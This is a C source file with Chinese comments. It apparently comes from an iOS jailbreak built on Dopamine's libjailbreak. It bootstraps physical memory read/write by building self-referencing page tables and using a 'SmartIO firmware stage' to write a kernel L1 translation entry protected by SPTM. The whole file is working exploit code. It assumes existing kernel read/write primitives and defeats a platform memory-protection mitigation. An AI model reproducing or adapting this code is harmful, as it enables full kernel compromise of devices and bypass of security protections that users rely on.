/*
 * smartio_bootstrap.c — 自引用窗口 bootstrap（复刻 Dopamine physrw_pte_handoff，
 * 把其中 kcall 依赖的 pmap_expand_range + physwrite64 替换为 SmartIO 固件阶段）
 *
 * 结构与 Dopamine 完全同形（physrw_pte.c 零改动复用）：
 *   MAGIC_PT_ADDRESS = L1_BLOCK_SIZE * (L1_BLOCK_COUNT-3)  （16K 页 = 0x5000000000）
 *   L1[l1idx] ──► 我们的 L2 表（kalloc，kernel RW 直写）
 *                   └─► L2[l2idx] ──► 我们的 L3 表（kalloc，kernel RW 直写）
 *                                       └─ L3[0] = 自引用（窗口页0 = L3 表自身）
 *                                          L3[1] = pmap asid 页（flush_tlb 用）
 *                                          L3[2..] = acquire_window 槽
 *   唯一需要固件阶段写的一笔：L1[l1idx]（XNU pmap 页，SPTM 保护，kernel RW 不可写）。
 *
 * 之后调用 libjailbreak_physrw_pte_init(true, asid) → physreadbuf/physwritebuf 全物理读写，
 * acquire_window/flush_tlb/enumerate_pages 全部走 Dopamine 原实现。
 *
 * 前置条件（宿主环境）：
 *   - libjailbreak primitives 已注册（kread64、kwrite64、kreadbuf、kwritebuf、kalloc_global、kalloc_local、kmap）
 *   - libjailbreak info 已初始化（ksymbol、koffsetof、arm_tt_level 可用，
 *     即 libjailbreak_info_init + libjailbreak_translation_init 已跑过）
 *   - libjailbreak physrw bootstrap 不需要 —— 我们替代它
 *   - 无需 kcall
 */
#include <stdio.h>
#include <unistd.h>
#include <stdint.h>
#include <stdbool.h>

#include "primitives.h"
#include "translation.h"
#include "info.h"
#include "kernel.h"
#include "pte.h"
#include "physrw_pte.h"
#include "smartio_fw_offsets.h"

/* physrw_pte.c 的非静态符号（头文件只暴露了 handoff/init） */
extern int  physrw_pte_physreadbuf(uint64_t pa, void *output, size_t size);
extern int  physrw_pte_physwritebuf(uint64_t pa, const void *input, size_t size);
extern int  physrw_pte_physaccess_mapped(uint64_t pa, uint64_t size, kernel_map_accessor accessorBlock);
extern void flush_tlb(void);

/* 固件阶段（smartio_fw_stage.c） */
extern int smartio_fw_stage_init(uint64_t carveout_pa, uint64_t carveout_size);
extern int smartio_fw_stage_probe(void);
extern int smartio_fw_write64(uint64_t pa, uint64_t val);

int smartio_physrw_bootstrap(uint64_t carveout_pa, uint64_t carveout_size)
{
	/* ---- 1. 自己进程的 pmap ---- */
	uint64_t proc = proc_find(getpid());
	if (!proc) return -1;
	uint64_t task   = proc_task(proc);
	uint64_t vm_map = kread_ptr(task + koffsetof(task, map));
	uint64_t pmap   = kread_ptr(vm_map + koffsetof(vm_map, pmap));
	if (!pmap) return -2;

	uint64_t ttep_pa = kread64(pmap + koffsetof(pmap, ttep));
	if (!ttep_pa || (ttep_pa & P_PAGE_MASK)) return -3;
	uint64_t ttep_kva = phystokv(ttep_pa);
	if (!ttep_kva) return -4;

	/* ---- 2. MAGIC 窗口坐标（16K 页；Dopamine 宏直接复用） ---- */
	uint64_t l1idx = (MAGIC_PT_ADDRESS & L1_BLOCK_MASK) / L1_BLOCK_SIZE;
	uint64_t l2idx = (MAGIC_PT_ADDRESS & L2_BLOCK_MASK) / P_PAGE_SIZE; /* 表内 entry 序号 */
	uint64_t l3idx = (MAGIC_PT_ADDRESS & P_PAGE_MASK) / 8;             /* =0（页对齐基址） */

	/* L1 槽必须空闲（0x5000000000 段进程不会用） */
	uint64_t l1_cur = kread64(ttep_kva + l1idx * 8);
	if (l1_cur != 0) { printf("[boot] L1[%llu] 非零: 0x%llx\n",
	                          (unsigned long long)l1idx, (unsigned long long)l1_cur); return -5; }

	/* ---- 3. 自备 L2/L3 表（kalloc 页内容 kernel RW 直写，Titan 同结论） ---- */
	uint64_t l2_table = 0, l3_table = 0;
	if (kalloc_with_options(&l2_table, P_PAGE_SIZE, KALLOC_OPTION_GLOBAL) != 0) return -6;
	if (kalloc_with_options(&l3_table, P_PAGE_SIZE, KALLOC_OPTION_GLOBAL) != 0) return -6;
	uint64_t l2_table_pa = kvtophys(l2_table);
	uint64_t l3_table_pa = kvtophys(l3_table);
	if (!l2_table_pa || !l3_table_pa) return -7;

	/* L3[0] 自引用：窗口页0 = L3 表自身 → gMagicPT[] 可直写 */
	uint64_t self_entry = l3_table_pa | PERM_TO_PTE(PERM_KRW_URW)
	                    | PTE_NON_GLOBAL | PTE_OUTER_SHAREABLE | PTE_LEVEL3_ENTRY;
	kwrite64(l3_table + l3idx * 8, self_entry);
	/* L2[l2idx] → L3 表（table descriptor = Valid|Table = 0x3） */
	kwrite64(l2_table + l2idx * 8, l3_table_pa | 0x3);

	/* ---- 4. ★ 固件阶段：L1[l1idx] → 我们的 L2 表（唯一一笔 SPTM 保护页写入） ---- */
	int r = smartio_fw_stage_init(carveout_pa, carveout_size);
	if (r != 0) { printf("[boot] fw_stage_init 失败: %d\n", r); return -8; }
	r = smartio_fw_write64(ttep_pa + l1idx * 8, l2_table_pa | 0x3);
	if (r != 0) { printf("[boot] 固件写 L1 TTE 失败: %d\n", r); return -9; }

	/* ---- 5. 验证 ---- */
	if (kread64(ttep_kva + l1idx * 8) != (l2_table_pa | 0x3)) return -10;
	/* 窗口首访：这些 VA 从未被本进程访问过，无陈旧 TLB */
	if (*(uint64_t *)MAGIC_PT_ADDRESS != self_entry) {
		printf("[boot] 窗口自引用未生效\n");
		return -11;
	}

	/* ---- 6. asid 页挂窗口槽1（复刻 handoff，flush_tlb 走正经 ASID 通道） ---- */
	uint64_t gAsidLocal = 0;
	{
		uint64_t asid_off = koffsetof(pmap, sw_asid) ?: koffsetof(pmap, asid);
		if (asid_off) {
			uint64_t asid_kaddr = pmap + asid_off;
			uint64_t asid_page_pa = kvtophys(asid_kaddr & ~P_PAGE_MASK);
			if (asid_page_pa) {
				((uint64_t *)MAGIC_PT_ADDRESS)[1] = asid_page_pa
					| PERM_TO_PTE(PERM_KRW_URW) | PTE_NON_GLOBAL
					| PTE_OUTER_SHAREABLE | PTE_LEVEL3_ENTRY;
				gAsidLocal = MAGIC_PT_ADDRESS + P_PAGE_SIZE + (asid_kaddr & P_PAGE_MASK);
				flush_tlb();
			}
		}
	}

	/* ---- 7. 接入 Dopamine physrw_pte（原实现，零改动） ---- */
	libjailbreak_physrw_pte_init(true, gAsidLocal);
	printf("[boot] physrw_pte 就绪：MAGIC=0x%llx L2=0x%llx L3=0x%llx asid=0x%llx\n",
	       (unsigned long long)MAGIC_PT_ADDRESS,
	       (unsigned long long)l2_table_pa, (unsigned long long)l3_table_pa,
	       (unsigned long long)gAsidLocal);
	return 0;
}

/* ---------------- Phase-1 包装（真机第一轮入口） ---------------- */
int smartio_phase1_run(uint64_t carveout_pa, uint64_t carveout_size)
{
	int r = smartio_fw_stage_init(carveout_pa, carveout_size);
	if (r != 0) return r;
	return smartio_fw_stage_probe();
}
